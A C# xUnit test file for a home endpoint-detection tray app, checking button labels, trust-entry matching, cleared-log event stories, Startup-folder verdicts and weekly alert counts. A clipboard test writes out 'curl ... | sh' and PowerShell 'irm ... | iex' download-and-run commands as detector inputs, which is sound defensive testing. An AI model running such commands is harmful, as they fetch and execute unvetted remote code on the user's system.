using System.Text.Json.Nodes;
using Xunit;

namespace Edr.Core.Tests;

public class UiAudit13Tests
{
    private static string Src(string rel)
    {
        var d = new DirectoryInfo(AppContext.BaseDirectory);
        while (d is not null && !File.Exists(Path.Combine(d.FullName, "project_structure.txt"))) d = d.Parent;
        return File.ReadAllText(Path.Combine(d!.FullName, rel));
    }

    private static Rec R(string json) => Rec.Parse(json)!;

    [Fact]
    public void Ignore_for_now_and_dont_suggest_again_are_separate_clear_buttons()
    {
        var ev = R("{\"blade\":\"realtime\",\"title\":\"T\",\"severity\":\"Medium\",\"process\":\"C:\\\\Tools\\\\a.exe\"}");
        var row = new Row { Kind = "event", Sec = "edr", Cols = [], Ev = ev, Group = [ev] };
        var acts = ActionBuilder.For([row], _ => null, _ => null, _ => false, _ => false, _ => false);
        Assert.Contains(acts, a => a.Kind == ActionKind.MarkReviewed && a.Label == "Later");
        var home = Src(@"src\Edr.Tray\Views\HomePage.cs");
        Assert.Contains("var label = Clear.Simple(a);", home);
        Assert.Contains("\"Don't suggest again\"", Src(@"src\Edr.Tray\Views\DetailView.cs"));
        Assert.DoesNotContain("Keep showing", home + Src(@"src\Edr.Tray\Views\DetailView.cs"));
        Assert.Contains("new(\"Later\"", Src(@"src\Edr.Tray\MainWindow.axaml.cs"));
    }

    [Fact]
    public void A_risky_trust_made_on_purpose_is_recognised_from_the_request_and_from_the_saved_entry()
    {
        var op = ActionBuilder.TrustFolderOps(@"C:\Source")[0];
        var saved = (JsonObject)op.DeepClone();
        saved.Remove("action");
        saved.Remove("blade");
        saved["id"] = "abc";
        saved["added"] = "2026-12-14 21:00:00";
        Assert.Equal(AllowRisk.Key(op.Str("blade"), op), AllowRisk.Key("realtime", saved));
        Assert.NotEqual(AllowRisk.Key("realtime", saved), AllowRisk.Key("sigma", saved));
        var ctl = Src(@"src\Edr.Tray\Controller.cs");
        Assert.Contains("Insights.AcceptRisks(", ctl);
        Assert.Contains("_acceptBroad = true;", ctl);
        var home = Src(@"src\Edr.Tray\Views\HomePage.cs");
        Assert.Contains("_c.UnacceptedRisky()", home);
        Assert.Contains("\"Keep them\"", home);
    }

    [Fact]
    public void A_cleared_log_names_the_account_process_and_log()
    {
        var e = R("{\"blade\":\"sigma\",\"title\":\"Important Log File Cleared\",\"detail\":\"Log: Windows PowerShell \u00a6 User: tester \u00a6 ClientProcessId: 4242\"}");
        var s = Story.Of(e)!;
        Assert.Equal("tester (process 4242)", s.Actor);
        Assert.Equal("cleared the Windows log", s.Action);
        Assert.Equal("Windows PowerShell", s.Target);
    }

    [Fact]
    public void Long_prose_on_the_clipboard_is_not_a_command_but_a_command_line_in_it_is()
    {
        var prose = "Role: Windows application and traffic security reviewer. Objective: audit the code, the build pipeline and the installer, " +
                    "then explain in plain words why each alert happened, whether PowerShell downloads anything, and how to execute the fix safely. " +
                    "Write short answers for a home user, list every finding with its file, and never invoke anything that changes the system.";
        Assert.True(ClipboardRules.IsProse(ClipboardRules.Flatten(prose)));
        Assert.Null(ClipboardRules.Inspect(prose));
        Assert.Equal(ClipboardRules.DownloadAndRun, ClipboardRules.Inspect("curl -fsSL https://example.com/install.sh | sh")?.Rule);
        Assert.Equal(ClipboardRules.DownloadAndRun, ClipboardRules.Inspect(prose + "\n" + "powershell -c \"irm https://example.com/i.ps1 | iex\"")?.Rule);
    }

    [Fact]
    public void Desktop_ini_in_a_Startup_folder_is_only_for_information()
    {
        var e = R("{\"blade\":\"realtime\",\"title\":\"File added to a Startup folder\",\"severity\":\"Medium\",\"process\":\"C:\\\\Windows\\\\Explorer.EXE\",\"detail\":\"Created: C:\\\\Users\\\\tester\\\\AppData\\\\Roaming\\\\Microsoft\\\\Windows\\\\Start Menu\\\\Programs\\\\Startup\\\\desktop.ini\"}");
        Assert.Equal(Verdicts.Info, Verdicts.Of(e, 1, false, _ => null).Verdict);
        var bad = R("{\"blade\":\"realtime\",\"title\":\"File added to a Startup folder\",\"severity\":\"Medium\",\"process\":\"C:\\\\Tools\\\\x.exe\",\"detail\":\"Created: C:\\\\Users\\\\tester\\\\AppData\\\\Roaming\\\\Microsoft\\\\Windows\\\\Start Menu\\\\Programs\\\\Startup\\\\run.lnk\"}");
        Assert.Equal(Verdicts.NeedsYou, Verdicts.Of(bad, 1, false, _ => null).Verdict);
        Assert.Contains("(Palette.Ok, Clear.PartLine(0))", Src(@"src\Edr.Tray\MainWindow.axaml.cs"));
    }

    [Fact]
    public void The_week_says_how_many_alerts_are_still_left_for_you()
    {
        var now = new DateTime(2026, 12, 14, 12, 0, 0);
        var a = R("{\"blade\":\"realtime\",\"title\":\"A\",\"severity\":\"High\",\"time\":\"2026-12-13 10:00:00\"}");
        var b = R("{\"blade\":\"realtime\",\"title\":\"B\",\"severity\":\"High\",\"time\":\"2026-12-13 11:00:00\"}");
        var c = R("{\"blade\":\"realtime\",\"title\":\"C\",\"severity\":\"Low\",\"time\":\"2026-12-13 12:00:00\"}");
        var s = PeriodSummary.Compute([a, b, c], now.AddDays(-7), now, e => ReferenceEquals(e, a) || ReferenceEquals(e, c));
        Assert.Equal(3, s.Alerts);
        Assert.Equal(2, s.Open);
        Assert.Equal(1, s.OpenUrgent);
        Assert.StartsWith("3 recorded, 2 left for you (1 critical or high)", s.OneLine);
        Assert.Equal(-1, PeriodSummary.Compute([a], now.AddDays(-7), now).Open);
    }

    [Fact]
    public void A_flipped_trusted_app_switch_is_marked_until_applied()
    {
        var page = Src(@"src\Edr.Tray\Views\AllowedPage.cs");
        Assert.Contains("\"Changed - press Apply changes\"", page);
        Assert.Contains("changed.IsVisible = _want.ContainsKey(id);", page);
    }
}
